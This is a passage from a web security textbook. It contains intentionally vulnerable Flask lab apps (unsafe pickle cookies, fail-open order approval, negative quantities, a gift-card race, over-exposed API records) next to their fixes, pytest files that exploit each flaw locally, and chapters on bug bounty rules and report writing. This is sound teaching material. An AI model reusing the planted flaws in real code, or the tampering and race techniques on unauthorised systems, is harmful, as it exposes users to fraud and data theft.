            # FIX: plain JSON data, signed so any change is detected.
            resp.set_cookie("prefs", signer.dumps({"theme": "dark"}))
        else:
            # VULNERABLE: a pickled object the client can replace.
            resp.set_cookie("prefs", base64.b64encode(pickle.dumps(Prefs("dark"))).decode())
        return resp

    @app.get("/prefs")
    def load():
        raw = request.cookies.get("prefs", "")
        if secure:
            try:
                data = signer.loads(raw)
            except BadSignature:
                audit_log.append("tampered prefs cookie rejected")
                abort(400)
            return jsonify(theme=data["theme"], is_admin=False)
        # VULNERABLE: pickle.loads on client data. Besides tampering with fields,
        # a crafted pickle can make the server call any function it likes.
        prefs = pickle.loads(base64.b64decode(raw))
        return jsonify(theme=prefs.theme, is_admin=prefs.is_admin)

    def risk_score(order: dict) -> int:
        # Stands in for a call to a fraud service that sometimes fails.
        if order.get("country") is None:
            raise KeyError("country")
        return 90 if order["total"] > 1000 else 10

    @app.post("/orders/approve")
    def approve():
        order = request.get_json(force=True)
        try:
            approved = risk_score(order) < 50
        except Exception as exc:
            if secure:
                # FIX: fail closed, log the event, show the user nothing internal.
                audit_log.append(f"risk check failed: {type(exc).__name__}")
                return jsonify(approved=False, error="could not verify order"), 503
            # VULNERABLE: fail open, and leak internals in the error.
            return jsonify(approved=True, debug=repr(exc))
        return jsonify(approved=approved)

    return app
```

```python
import base64
import pickle

from labs.integrity import Prefs, create_app


def test_pickled_cookie_can_be_tampered_with():
    vulnerable = create_app(secure=False).test_client()
    forged = base64.b64encode(pickle.dumps(Prefs("dark", is_admin=True))).decode()
    vulnerable.set_cookie("prefs", forged)
    assert vulnerable.get("/prefs").get_json()["is_admin"] is True


class CallsAFunction:
    """Shows why pickle is dangerous: unpickling calls whatever __reduce__ names.
    Here it is the harmless built-in `sorted`; an attacker would name something worse."""
    def __reduce__(self):
        return (sorted, ("cba",))


def test_unpickling_calls_attacker_chosen_functions():
    assert pickle.loads(pickle.dumps(CallsAFunction())) == ["a", "b", "c"]


def test_signed_json_cookie_rejects_changes():
    app = create_app(secure=True)
    client = app.test_client()
    client.get("/prefs/save")
    assert client.get("/prefs").get_json() == {"theme": "dark", "is_admin": False}
    good = client.get_cookie("prefs").value
    client.set_cookie("prefs", good[:-2] + ("AA" if not good.endswith("AA") else "BB"))
    assert client.get("/prefs").status_code == 400
    assert app.config["audit_log"] == ["tampered prefs cookie rejected"]


def test_fail_open_approves_a_broken_order():
    order = {"total": 5000}  # missing country makes the risk check throw
    vulnerable = create_app(secure=False).test_client()
    resp = vulnerable.post("/orders/approve", json=order).get_json()
    assert resp["approved"] is True and "KeyError" in resp["debug"]

    app = create_app(secure=True)
    resp = app.test_client().post("/orders/approve", json=order)
    assert resp.status_code == 503 and resp.get_json()["approved"] is False
    assert "debug" not in resp.get_json()
    assert app.config["audit_log"] == ["risk check failed: KeyError"]
    assert app.test_client().post("/orders/approve",
                                  json={"total": 50, "country": "GB"}).get_json()["approved"] is True
```

1. **Tampering with a pickled cookie.** The attacker pickles their own `Prefs` object with `is_admin=True`, Base64-encodes it, and the vulnerable server believes it.
2. **Why pickle means code execution.** `CallsAFunction` shows the mechanism with a harmless built-in: unpickling calls whatever function the object's `__reduce__` method names, with arguments the attacker chooses. A real attacker names a function that runs a command, which is why Python's documentation warns never to unpickle untrusted data ([Python pickle documentation](https://docs.python.org/3/library/pickle.html)). The lab deliberately goes no further than that demonstration.
3. **Signed JSON.** The fixed version stores plain JSON signed with `itsdangerous`, the library Flask itself uses for session cookies. Changing one character breaks the signature, the request is refused, and the event is logged.
4. **Failing open.** An order without a country makes the risk check throw `KeyError`. The vulnerable handler catches the exception and approves the order anyway, then leaks the exception in a `debug` field. The fixed handler fails closed with a `503`, records the failure in its audit log, and shows the user nothing internal.

### 14.9 Practice targets

- **Juice Shop:** challenges include finding a confidential document and a developer backup on an exposed file listing, provoking an error that reveals the stack, accessing an exposed metrics endpoint, and identifying a vulnerable library from the application's own files.
- **DVWA:** the PHP info page and the Setup page reveal configuration details, and the Cryptography module (in recent versions) covers weak encoding and encryption.
- **Web Security Academy:** the information disclosure topic and the insecure deserialization topic, which covers serialized object tampering in PHP, Java and Ruby ([information disclosure labs](https://portswigger.net/web-security/information-disclosure), [deserialization labs](https://portswigger.net/web-security/deserialization)).

### 14.10 Exercises

1. Write a checklist of ten misconfiguration checks you would run against a new web application in your lab, and the tool or request for each.
2. Decode the Base64 value in the vulnerable lab's `prefs` cookie after calling `/prefs/save`. What in the decoded bytes tells you it is a Python pickle?
3. Rewrite the fixed `approve` handler so that it also rejects orders where `total` is not a positive number, before calling the risk check.
4. Why is "the app uses jQuery 1.8.3" not, on its own, a valid bug bounty report? What would make it one?
5. List four events a shop application should log for security, and one piece of data it must never log.

## Chapter 15: Business logic flaws and race conditions

Business logic flaws are mistakes in the rules of the application itself: a shop that accepts negative quantities, a coupon that can be applied twice, a gift card that can be spent in parallel. Scanners almost never find them, because nothing about the requests looks malicious. They pay well in bug bounties for the same reason, and finding them takes curiosity about how the business works more than knowledge of payloads.

### 15.1 Common logic flaws

- **Trusting client-side values.** Prices, totals, discounts or shipping costs sent from the browser and accepted by the server.
- **Unexpected numbers.** Negative quantities, zero, fractions where integers are expected, huge values that overflow, and rounding that can be repeated for profit.
- **Skipping steps.** Going straight from "add to basket" to "order confirmed" without the payment step, or calling the final step of an approval workflow directly.
- **Repeating steps.** Applying the same discount code twice, claiming a sign-up bonus on every new account, or replaying a "refund" request.
- **State confusion.** Changing your email after verification, cancelling an order after it ships but keeping the refund, or downgrading a subscription while keeping paid features.
- **Mixed assumptions between components.** One service treats a value as dollars and another as cents, or one validates a field that another later ignores.

To find them, learn the rules first: read the help pages, terms and pricing, and complete each flow normally. Then ask, at every step, "what if I don't do what's expected?" Change one value at a time in Repeater and watch what the application believes afterwards.

### 15.2 Race conditions

A race condition occurs when the outcome depends on the timing of concurrent requests. The most common web form is a **limit overrun**: the application checks a limit (the card has a balance, the coupon is unused, the user has not voted) and then updates it, and several requests arriving together all pass the check before any of them updates the state. This is a time-of-check to time-of-use (TOCTOU) gap.

Network jitter used to make races hard to hit remotely. PortSwigger's 2023 research introduced the **single-packet attack**, which holds back the final frame of 20 to 30 HTTP/2 requests and then sends all those final frames in one TCP packet, so the requests complete almost simultaneously ([PortSwigger research](https://portswigger.net/research/the-single-packet-attack-making-remote-race-conditions-local)). Burp Repeater can send a group of tabs in parallel using this technique, and the Turbo Intruder extension offers finer control.

Race testing creates real side effects, such as duplicate orders or negative balances. Test with your own accounts, use small batches, and say in your report exactly how many requests you sent.

### 15.3 Lab: a negative quantity and a single-use gift card spent many times

```python
"""Chapter 15 lab: business logic flaws and a limit-overrun race condition."""
import threading
import time

from flask import Flask, jsonify, request

PRICES = {"book": 30.00, "course": 200.00}


def create_app(secure: bool = False) -> Flask:
    app = Flask(__name__)
    state = {"gift_card_balance": 50.00, "redeemed": 0}
    lock = threading.Lock()

    @app.post("/cart/total")
    def cart_total():
        items = request.get_json(force=True)["items"]
        total = 0.0
        for item in items:
            qty = item["qty"]
            if secure and (not isinstance(qty, int) or not 1 <= qty <= 100):
                # FIX: the server enforces the business rule, not the form's min="1".
                return jsonify(error="quantity must be a whole number from 1 to 100"), 400
            total += PRICES[item["sku"]] * qty
        return jsonify(total=round(total, 2))

    @app.post("/giftcard/redeem")
    def redeem():
        amount = 50.00
        if secure:
            # FIX: check and update in one atomic step. In a database, use one
            # conditional UPDATE ... WHERE balance >= ? or a row lock.
            with lock:
                if state["gift_card_balance"] < amount:
                    return jsonify(error="card already used"), 409
                state["gift_card_balance"] -= amount
                state["redeemed"] += amount
            return jsonify(credited=amount)
        # VULNERABLE: time-of-check to time-of-use gap.
        if state["gift_card_balance"] < amount:
            return jsonify(error="card already used"), 409
        time.sleep(0.05)  # stands in for a slow database round trip
        state["gift_card_balance"] -= amount
        state["redeemed"] += amount
        return jsonify(credited=amount)

    @app.get("/giftcard/state")
    def card_state():
        return jsonify(state)

    return app
```

```python
import threading

from labs.logic import create_app


def test_negative_quantity_lowers_the_total():
    cart = {"items": [{"sku": "course", "qty": 1}, {"sku": "book", "qty": -6}]}
    vulnerable = create_app(secure=False).test_client()
    assert vulnerable.post("/cart/total", json=cart).get_json()["total"] == 20.0

    fixed = create_app(secure=True).test_client()
    assert fixed.post("/cart/total", json=cart).status_code == 400


def fire_in_parallel(app, n=10):
    """Send n requests at (nearly) the same moment, like Burp Repeater's parallel send."""
    barrier = threading.Barrier(n)
    codes = []

    def worker():
        client = app.test_client()
        barrier.wait()
        codes.append(client.post("/giftcard/redeem").status_code)

    threads = [threading.Thread(target=worker) for _ in range(n)]
    for t in threads:
        t.start()
    for t in threads:
        t.join()
    return codes


def test_race_redeems_a_single_use_card_many_times():
    app = create_app(secure=False)
    codes = fire_in_parallel(app)
    state = app.test_client().get("/giftcard/state").get_json()
    assert codes.count(200) > 1
    assert state["redeemed"] > 50 and state["gift_card_balance"] < 0

    app = create_app(secure=True)
    codes = fire_in_parallel(app)
    state = app.test_client().get("/giftcard/state").get_json()
    assert codes.count(200) == 1
    assert state == {"gift_card_balance": 0.0, "redeemed": 50.0}
```

1. **Negative quantity.** A course costs 200 and the attacker adds six books at quantity `-6`, so the total drops to 20. The web form's `min="1"` attribute only constrains honest browsers. The fixed version enforces the quantity rule on the server.
2. **Limit overrun.** The vulnerable redeem handler checks the gift card's balance, waits briefly to simulate a database round trip, then deducts. `fire_in_parallel` releases ten threads at once through a barrier, much as Burp Repeater's parallel group send does, and several redemptions succeed on a card worth one. The fixed version makes the check and the update one atomic step behind a lock, so exactly one request succeeds.

The `time.sleep` in the lab widens the race window to make the test reliable. Real windows are often only milliseconds wide, which is why the single-packet technique matters.

### 15.4 Practice targets

- **Juice Shop:** challenges include placing an order that makes you rich (think about quantities), using an expired coupon, and liking a review more than once, which is a race.
- **Web Security Academy:** the business logic vulnerabilities topic (excessive trust in client-side controls, flawed handling of unconventional input, inconsistent security controls, workflow validation) and the race conditions topic, starting with the Apprentice lab "Limit overrun race conditions" ([logic flaw labs](https://portswigger.net/web-security/logic-flaws), [race condition labs](https://portswigger.net/web-security/race-conditions)).

### 15.5 The fixes

**For logic flaws:**

1. Compute prices, totals and discounts on the server from trusted data; never accept them from the client.
2. Validate every input against the business rule, including type, range and sign.
3. Model workflows as explicit states and check the current state on every step.
4. Write abuse cases alongside user stories, and test them: "a user applies the same coupon twice" deserves a test as much as "a user applies a coupon".

**For race conditions:**

1. **Make check-and-update atomic.** In SQL, a single conditional statement such as `UPDATE cards SET balance = balance - 50 WHERE id = ? AND balance >= 50` succeeds for at most one request; check the number of rows it changed.
2. **Use database constraints.** A unique index on `(user_id, coupon_id)` lets the database refuse the second redemption even if application code races.
3. **Lock deliberately.** `SELECT ... FOR UPDATE` inside a transaction, or a distributed lock for state spread across services.
4. **Use idempotency keys** for operations that clients may retry, such as payments, so a repeated request returns the first result instead of acting twice.

### 15.6 Exercises

1. Remove the `time.sleep` from the vulnerable lab and run the race test twenty times. How often does it still succeed, and what does that tell you about real-world race windows?
2. Rewrite the fixed redeem handler to use an SQLite table and a single conditional `UPDATE`, without a Python lock. Test it with `fire_in_parallel`.
3. Find two more ways to abuse the `/cart/total` endpoint in the vulnerable lab besides a negative quantity. Does the fixed version stop them?
4. A referral program gives both users 10 credits when a new user signs up with a referral code. List three ways it could be abused, and a control for each.
5. Explain to a product manager, in plain words, why a race condition is a real bug and not "just a timing issue".

## Chapter 16: API security

Most modern applications are an API with a front end on top, and mobile apps, partners and other services call the same API directly. APIs expose the application's real logic with nothing in the way, so access control and data exposure flaws show up there first. OWASP maintains a separate API Security Top 10, last updated in 2023.

### 16.1 The OWASP API Security Top 10 (2023)

| ID | Risk | Where this book covers it |
| --- | --- | --- |
| API1:2023 | Broken Object Level Authorization | Chapter 9 (IDOR) |
| API2:2023 | Broken Authentication | Chapter 10 |
| API3:2023 | Broken Object Property Level Authorization | This chapter and Chapter 9 (mass assignment) |
| API4:2023 | Unrestricted Resource Consumption | This chapter |
| API5:2023 | Broken Function Level Authorization | Chapter 9 |
| API6:2023 | Unrestricted Access to Sensitive Business Flows | This chapter and Chapter 15 |
| API7:2023 | Server Side Request Forgery | Chapter 12 |
| API8:2023 | Security Misconfiguration | Chapter 14 |
| API9:2023 | Improper Inventory Management | This chapter |
| API10:2023 | Unsafe Consumption of APIs | This chapter |

Source: [OWASP API Security Project](https://owasp.org/www-project-api-security/).

### 16.2 Finding and reading the API

Start with the traffic the front end produces, then look for documentation: OpenAPI files (`/openapi.json`, `/swagger.json`, `/api-docs`), Postman collections in public repositories, and GraphQL endpoints (`/graphql`). Import an OpenAPI file into Burp or Postman and you have a list of every operation, including those the interface never calls. Mobile apps often talk to older or less protected API versions than the website.

**Improper inventory management (API9)** is about forgotten endpoints: `/api/v1/` still running beside `/api/v2/` without the newer authorization checks, staging hosts with production data, or debug endpoints left deployed. Whether you may test such hosts depends on the program's scope.

### 16.3 Property-level authorization (API3)

API3 merges two older risks:

- **Excessive data exposure.** The API returns whole database records and relies on the front end to show only some fields. Look at raw responses in Burp, not at the page: password hashes, email addresses, internal flags and other users' details often sit in JSON the interface ignores.
- **Mass assignment.** The API accepts fields the client should not set (Chapter 9).

Both are fixed with explicit response and request schemas: the API states which fields each role may read and write.

### 16.4 Unrestricted resource consumption (API4) and business flows (API6)

APIs that do work for each request can be pushed into doing too much: page sizes with no maximum, uploads with no size limit, expensive searches, or operations that cost the owner money per call, such as sending text messages or emails. A `limit=100000` that returns the whole user table is both a data exposure and a denial-of-service risk. Test with modest values; you only need to show that a limit is missing, not to exhaust the server.

API6 covers flows that are legitimate one at a time but harmful at scale: bots buying all limited stock, mass account creation for bonuses, or automated reservations. Fixes are business-level: rate limits per account and device, bot detection and purchase limits.

### 16.5 Unsafe consumption of APIs (API10)

Applications trust data from third-party and internal APIs more than user input, even when those APIs can be influenced by attackers, for example a partner's API that returns user-supplied names. Treat every API response as untrusted input: validate it, encode it on output, enforce timeouts, and do not follow redirects blindly.

### 16.6 GraphQL

GraphQL exposes one endpoint and lets the client ask for exactly the fields it wants. It brings its own testing points:

- **Introspection.** If enabled, a `__schema` query returns the whole schema, including types and fields the interface never uses. Even with introspection off, many servers suggest field names in error messages ("Did you mean `password`?").
- **Authorization per resolver.** Every field and nested object needs its own check. A `user(id: 5) { orders { cardLast4 } }` query can reach data through a relationship that skips the check on `orders`.
- **Batching and aliases.** One request can contain many operations, or the same field many times under different aliases. That lets attackers try hundreds of passwords or one-time codes in a single HTTP request, past rate limits that count requests.
- **Query depth and cost.** Deeply nested queries can exhaust the server; limit depth and cost.

The InQL Burp extension and the Web Security Academy's GraphQL topic are good places to practise ([GraphQL labs](https://portswigger.net/web-security/graphql)).

### 16.7 Lab: an API that returns too much

The Chapter 16 lab lists users with paging. The vulnerable version returns entire user records and accepts any page size.

```python
"""Chapter 16 lab: API flaws: excessive data exposure and unrestricted resource use."""
from flask import Flask, jsonify, request

USERS = [{"id": i, "username": f"user{i}", "email": f"user{i}@shop.example",
          "password_hash": f"$argon2id$v=19$m=65536,t=3,p=4$lab{i}", "is_admin": i == 1}
         for i in range(1, 2001)]
PUBLIC_FIELDS = ("id", "username")
MAX_PAGE_SIZE = 50


def create_app(secure: bool = False) -> Flask:
    app = Flask(__name__)

    @app.get("/api/v1/users")
    def list_users():
        try:
            limit = int(request.args.get("limit", 20))
            offset = int(request.args.get("offset", 0))
        except ValueError:
            return jsonify(error="limit and offset must be integers"), 400
        if secure:
            # FIX: clamp page size and reject nonsense values.
            if limit < 1 or offset < 0:
                return jsonify(error="limit must be >= 1 and offset >= 0"), 400
            limit = min(limit, MAX_PAGE_SIZE)
        page = USERS[offset:offset + limit]
        if secure:
            # FIX: return only the fields this caller needs (an explicit response schema).
            page = [{k: u[k] for k in PUBLIC_FIELDS} for u in page]
        # VULNERABLE when not secure: whole database records go to the client and the
        # front end is trusted to hide the sensitive fields.
        return jsonify(users=page, count=len(page))

    return app
```

```python
from labs.api import create_app


def test_excessive_data_exposure():
    vulnerable = create_app(secure=False).test_client()
    user = vulnerable.get("/api/v1/users").get_json()["users"][0]
    assert "password_hash" in user and "email" in user

    fixed = create_app(secure=True).test_client()
    assert fixed.get("/api/v1/users").get_json()["users"][0] == {"id": 1, "username": "user1"}


def test_unbounded_page_size():
    vulnerable = create_app(secure=False).test_client()
    assert vulnerable.get("/api/v1/users?limit=100000").get_json()["count"] == 2000

    fixed = create_app(secure=True).test_client()
    assert fixed.get("/api/v1/users?limit=100000").get_json()["count"] == 50
    assert fixed.get("/api/v1/users?limit=-1").status_code == 400
```

1. **Excessive data exposure.** Each record in the vulnerable response includes the user's email, password hash and admin flag. The fixed version builds each response from an explicit list of public fields.
2. **Unbounded page size.** `limit=100000` returns all 2,000 users in one response from the vulnerable version. The fixed version clamps the page size to 50 and rejects negative values.

### 16.8 Practice targets

- **Juice Shop:** its REST API under `/rest/` and `/api/` exposes more than its interface; several challenges involve reading other users' data and finding endpoints the interface does not use.
- **crAPI** (Completely Ridiculous API) is an OWASP project built to teach the API Security Top 10, with a vehicle-owner app and a shop, run locally with Docker ([OWASP crAPI](https://owasp.org/www-project-crapi/)).
- **Web Security Academy:** the API testing topic (documentation discovery, mass assignment, server-side parameter pollution) and the GraphQL topic ([API testing labs](https://portswigger.net/web-security/api-testing)).

### 16.9 The fixes in summary

- Authorize every object, property and function on the server (Chapters 9 and 10).
- Define explicit request and response schemas per role, and serialize from them.
- Cap page sizes, upload sizes, query depth and cost; rate-limit per user and per client.
- Keep an inventory of every API version and host, retire old versions, and apply the same controls to all of them.
- Treat third-party API data as untrusted input.
- For GraphQL, disable introspection in production if the schema is not public, authorize in each resolver, and limit batching, aliases and depth.

### 16.10 Exercises

1. Add a `GET /api/v1/users/<id>` endpoint to the lab that returns one user. Make the fixed version return the full record only when the caller asks for their own ID, and public fields otherwise. Use a header to identify the caller.
2. Why does the lab clamp an oversized `limit` to 50 instead of rejecting it with an error? When would rejecting be better?
3. Write a GraphQL query that uses aliases to try three different one-time codes in a single request against a hypothetical `verifyCode(code: String!)` mutation. Why might this bypass a rate limit?
4. Pick three API Security Top 10 risks and describe, for each, one test you would run against Juice Shop's API.
5. Explain the difference between API1 and API3 with an example of each.

## Part III: Bug bounties

Part III turns lab skills into professional practice. A bug bounty program is permission to test, with rules, and a promise to pay or credit you for valid findings. Working within those rules, and communicating well, matters as much as technical skill.

## Chapter 17: How bug bounty programs work

A bug bounty program is an organisation's public or private invitation to find and report security flaws in named systems, usually in exchange for money, under rules the organisation sets. Read those rules as a contract: they define what you may test, how, and what protection you get for doing so.

### 17.1 Disclosure programs and bounty programs

- A **vulnerability disclosure program (VDP)** gives researchers a sanctioned way to report flaws, usually with a promise not to take legal action, but no payment. Many governments and companies run one; US federal civilian agencies have been required to publish one since CISA Binding Operational Directive 20-01 in 2020 ([BOD 20-01](https://www.cisa.gov/binding-operational-directive-20-01)).
- A **bug bounty program (BBP)** adds rewards, typically scaled by severity.
- **Public programs** are open to anyone. **Private programs** are invitation-only, often offered to researchers with a record of valid reports on a platform.

Most programs run on a platform such as HackerOne, Bugcrowd, Intigriti or YesWeHack, which provides the report inbox, triage staff, payments and dispute handling. Large companies such as Google, Microsoft and Apple also run their own programs.

### 17.2 Reading a program brief

Before you send a single request, read the whole policy page. Note:

1. **In-scope assets**, listed precisely: domains, wildcards such as `*.shop.example`, mobile apps, API hosts, sometimes source code repositories.
2. **Out-of-scope assets**, often including third-party services the company uses (help desks, status pages, marketing platforms), recently acquired companies and staging environments. Third-party systems belong to someone else, and the program cannot authorize you to test them.
3. **Prohibited techniques.** Almost always: denial of service, social engineering of staff, physical attacks, spam, and accessing other users' data beyond the minimum needed to show impact. Many programs cap request rates, ban automated scanners, or require a header that identifies your traffic.
4. **Excluded vulnerability types.** Common exclusions are self-XSS, missing security headers without an exploit, clickjacking on pages with no sensitive action, logout CSRF, software version disclosure, missing email-security DNS records, and rate limiting on non-sensitive endpoints. Reporting these wastes everyone's time.
5. **Rewards and severity.** Most programs publish a reward table by severity, often based on CVSS or, on Bugcrowd, on its Vulnerability Rating Taxonomy, which assigns baseline priorities from P1 (most severe) to P5 ([Bugcrowd VRT](https://bugcrowd.com/vrt)).
6. **Disclosure rules.** Whether you may publish details after a fix, and with what notice.
7. **Safe harbor.** What legal protection the program offers (Section 17.4).
8. **Test accounts and credentials.** Some programs provide them or describe how to sign up, and ask you to use an email alias such as the `@wearehackerone.com` address HackerOne gives each researcher, so they can recognise your accounts.

When anything is ambiguous, ask the program before testing, through the platform's messaging, and keep the answer. "I assumed it was in scope" does not help after the fact.

### 17.3 Severity scoring

The Common Vulnerability Scoring System (CVSS), maintained by FIRST, is the most widely used severity scale. Version 4.0 was published in November 2023, with metric groups for base, threat, environmental and supplemental properties ([CVSS v4.0](https://www.first.org/cvss/v4.0/specification-document)). Many programs still score with CVSS 3.1. Scores run from 0 to 10, usually banded as low, medium, high and critical.

Treat any score as a starting point for a conversation. Programs adjust severity for their own context: an IDOR exposing order histories of a few test accounts is not the same as one exposing millions of customers' addresses. Argue severity with facts about impact, never with pressure.

### 17.4 Safe harbor

Safe harbor is the program's promise that research done in good faith and within its rules is authorized, and that it will not pursue legal action against you for it. Two efforts have standardised the wording:

- **disclose.io** publishes open-source policy terms that programs can adopt. Bugcrowd distinguishes programs with **full** safe harbor, which commit to all the required elements, from **partial** safe harbor, where the commitment is weaker ([Bugcrowd documentation](https://docs.bugcrowd.com/researchers/disclosure/disclose-io-and-safe-harbor/), [disclose.io terms](https://github.com/disclose/dioterms)).
- **HackerOne's Gold Standard Safe Harbor**, announced on 16 November 2022, is a short statement that programs adopt in place of their own wording, explicitly authorizing good-faith research ([HackerOne](https://www.hackerone.com/press-release/hackerone-announces-gold-standard-safe-harbor-improve-protections-good-faith-security)).

Safe harbor covers only in-scope work that follows the rules. Testing an out-of-scope host, or using a banned technique, is not covered, even inside an otherwise generous program. Safe harbor is also only as strong as the organisation's commitment; it cannot bind third parties or prosecutors in every country. The DOJ policy described in Chapter 1 adds some comfort in the United States, but the safest position is always clear written scope.

### 17.5 What happens after you submit

1. **Triage.** Platform or company staff reproduce the report. They may ask questions; answer promptly and precisely.
2. **Validation and severity.** The report is accepted as valid, marked as a duplicate of an earlier report, or closed as informational, not applicable or out of scope.
3. **Reward.** Bounties are usually paid when a report is triaged or when it is resolved, depending on the program.
4. **Fix and retest.** Some programs ask you to confirm the fix, sometimes for an extra reward.
5. **Disclosure.** If the program allows it, the report may be published, with or without your write-up.

Duplicates are a fact of life: if someone reported the same flaw first, the first reporter usually gets the reward. That is why depth beats breadth. Common flaws on popular targets are found within hours of launch; subtle logic and access control flaws deep inside features last much longer.

Platforms track your record. Valid reports raise your reputation and lead to private invitations; invalid and out-of-scope reports lower it. A few careful reports are worth more than many speculative ones.

### 17.6 Choosing programs

- **Start with VDPs and programs with wide scope** that welcome new researchers. Competition is lower, and the experience of writing reports and talking to triage teams is worth more than early payouts.
- **Pick applications you understand.** If you know how a booking system or an online shop is supposed to work, you will notice when it does not.
- **Prefer depth.** Learn one target thoroughly over weeks: its roles, features, API, mobile apps and changes over time. New features are where new bugs appear, so watch for releases.
- **Read disclosed reports.** HackerOne's Hacktivity and many researchers' write-ups show what valid findings look like and how they were reported.

### 17.7 Money, taxes and contracts

Bounties are income. Platforms collect tax forms and some countries' laws restrict who can be paid. Read the platform's terms, which you accept when you join; they govern confidentiality, payment and disputes. Some private programs also require you to agree to non-disclosure terms. Never accept payment outside the platform for a finding, and never ask for payment as a condition of telling an organisation about a flaw: that is extortion, not research.

### 17.8 Exercises

1. Choose a public program on any major platform and summarise its scope, exclusions and safe harbor in ten lines. Do not test it.
2. For each of these, say whether a typical program would accept it and why: missing `X-Frame-Options` on the marketing home page; reflected XSS on the main app that steals CSRF tokens; an IDOR exposing other users' invoices; a `.git` folder on `staging.shop.example` when only `www.shop.example` is in scope.
3. Score the IDOR from the Chapter 9 lab with CVSS 4.0 using FIRST's online calculator, and write one sentence justifying each metric you chose.
4. A program's scope lists `*.shop.example` and its out-of-scope list includes `help.shop.example (hosted by a third party)`. You find a flaw on `help.shop.example`. What do you do?
5. Explain the difference between full and partial safe harbor, and why it matters to you.

## Chapter 18: Writing reports and coordinated disclosure

A vulnerability nobody understands does not get fixed. The report is the product of all your testing: it has to let a busy triage engineer reproduce the flaw in minutes, understand why it matters, and see how to fix it. Good reports get triaged faster, rated more fairly and paid more often.

### 18.1 What a good report contains

1. **Title.** The flaw, where it is, and what it allows: "IDOR in `/api/invoices/{id}` lets any user read other customers' invoices". Not "Critical bug!!!".
2. **Summary.** Two or three sentences a manager could read.
3. **Affected asset.** The exact host, endpoint, parameter and, for apps, version.
4. **Severity.** Your rating, with the CVSS vector if the program uses it, and one sentence justifying it.
5. **Steps to reproduce.** Numbered, complete and minimal. Include the accounts you used (your own test accounts), exact requests, and what to look for at each step.
6. **Proof of concept.** Raw HTTP requests and responses, trimmed to what matters, or a short script. Screenshots and a short video help with complex flows but never replace raw requests.
7. **Impact.** What a real attacker could do, in realistic business terms, without exaggeration. "An attacker can read the name, address and order history of every customer by changing one number" beats "full database compromise".
8. **Remediation.** A short, specific suggestion. You are not the developer, but naming the fix ("check `invoice.owner_id` against the session user before returning it") shows you understand the flaw and speeds the fix.
9. **What you accessed.** State what data you saw, that you used only your own accounts where possible, and that you have deleted anything you saved. This builds trust and protects you.

### 18.2 A worked example

Here is a report for the Chapter 9 lab's IDOR, written as if the lab were an in-scope program target.

```markdown
## Title
IDOR in GET /api/invoices/{id} lets any authenticated user read other users' invoices

## Summary
The invoice endpoint returns any invoice by ID without checking that it belongs to the
logged-in user. Any customer can read every other customer's invoices by changing the ID.

## Asset
http://127.0.0.1:5000/api/invoices/{id} (Chapter 9 lab, vulnerable build)

## Severity
High. CVSS:4.0/AV:N/AC:L/AT:N/PR:L/UI:N/VC:H/VI:N/VA:N/SC:N/SI:N/SA:N
Low-privileged network attacker, no user interaction, full read access to invoice data.

## Steps to reproduce
1. Log in as test account A ("alice", token `token-alice`). Note that her invoice is 101.
2. Send this request with account A's token, asking for invoice 102:

   GET /api/invoices/102 HTTP/1.1
   Host: 127.0.0.1:5000
   Authorization: Bearer token-alice

3. The response is 200 OK and contains invoice 102, which belongs to test account B ("bob"):

   {"id": 102, "owner_id": 2, "total": 980.0}

## Impact
Any customer can read the totals and ownership of every invoice in the system by iterating
over IDs. In production this endpoint would expose customers' purchase history.

## Suggested fix
Check that the invoice's owner_id matches the authenticated user (or that the user is an
admin) before returning it, ideally by including the owner in the database query. Return
404 for invoices the user does not own.

## Data accessed
Only invoices 101 and 102, both belonging to my own test accounts. No data was retained.
```

Notice what it leaves out: no speculation about other endpoints, no list of every ID tried, no demand for a reward. One clear flaw, proven, with its impact and fix.

### 18.3 Communicating with programs

- **Be patient and polite.** Triage teams handle large volumes. Programs usually publish response targets; wait for them before following up, and follow up once, briefly.
- **Answer questions precisely.** If triage cannot reproduce, reproduce it again yourself first, then explain what differs. Often it is account state, an expired token or a region.
- **Disagree with evidence.** If you think a severity rating is wrong, explain the concrete impact once. If you cannot agree, platforms offer mediation.
- **Never threaten.** Hinting that you will publish, or that others will find the flaw, if you are not paid more, ends your relationship with the program and may be treated as extortion.
- **Keep it confidential** until disclosure is agreed.

### 18.4 Coordinated disclosure without a program

Sometimes you find a flaw in a system with no bug bounty and no disclosure policy, perhaps in open-source software you were testing in your own lab, or something you noticed while using a site normally without testing it. Coordinated vulnerability disclosure is the norm for this situation: report privately to the owner, give them reasonable time to fix, and publish only after a fix or an agreed deadline.

1. **Find the right contact.** Check `/.well-known/security.txt` (RFC 9116), a security page, or the project's `SECURITY.md` file. Avoid general support channels for sensitive details.
2. **If you cannot reach the owner,** coordinators such as CERT/CC or your national computer security incident response team can act as an intermediary. CERT/CC's policy is to publish 45 days after the initial report, whether or not a fix exists, with exceptions in extenuating circumstances ([CERT/CC disclosure policy](https://certcc.github.io/certcc_disclosure_policy/)).
3. **Agree a timeline.** Common deadlines range from 45 to 90 days. Google Project Zero's current policy gives vendors 90 days, and 7 days when a flaw is being exploited in the wild, and it has announced shorter deadlines from 2027 ([Project Zero policy](https://projectzero.google/vulnerability-disclosure-policy.html)).
4. **Request a CVE identifier** if the flaw is in software others run. CVE Numbering Authorities, often the vendor itself, assign them.

Organisations that receive reports should follow the international standards ISO/IEC 29147 (vulnerability disclosure) and ISO/IEC 30111 (vulnerability handling processes) ([ISO/IEC 29147:2018](https://www.iso.org/standard/72311.html), [ISO/IEC 30111:2019](https://www.iso.org/standard/69725.html)). Knowing them helps you understand what a well-run process looks like.

Remember Chapter 1: noticing something while using a site normally is not the same as testing it. Do not run attack payloads against a system without permission to "confirm" a suspicion. Report what you observed, and let the owner investigate.

### 18.5 Publishing write-ups

Public write-ups teach the community and build your reputation. Publish only with the program's permission or after the agreed disclosure date, redact personal data, internal hostnames and anything the program asks you to remove, and credit the team that fixed it. A respectful write-up makes organisations more willing to work with researchers.

### 18.6 Exercises

1. Write a full report, in the format of Section 18.2, for the mass assignment flaw in the Chapter 9 lab.
2. Rewrite this weak title and summary: "XSS found!!! Your site is hackable, please fix ASAP and pay bounty."
3. Triage replies to your report: "We cannot reproduce; the endpoint returns 401." List three things you would check before replying.
4. Write the first email you would send to an open-source project whose `SECURITY.md` names a security contact, reporting the zip slip flaw from Chapter 13 in its import feature. Keep it under 150 words.
5. Explain why a report should include what data you accessed and that you deleted it.

## Chapter 19: Building a practice and a career

Web security rewards steady, deliberate practice more than talent. This last chapter suggests a learning path, the habits that separate consistent researchers from occasional ones, and the careers the skills lead to.

### 19.1 A learning path

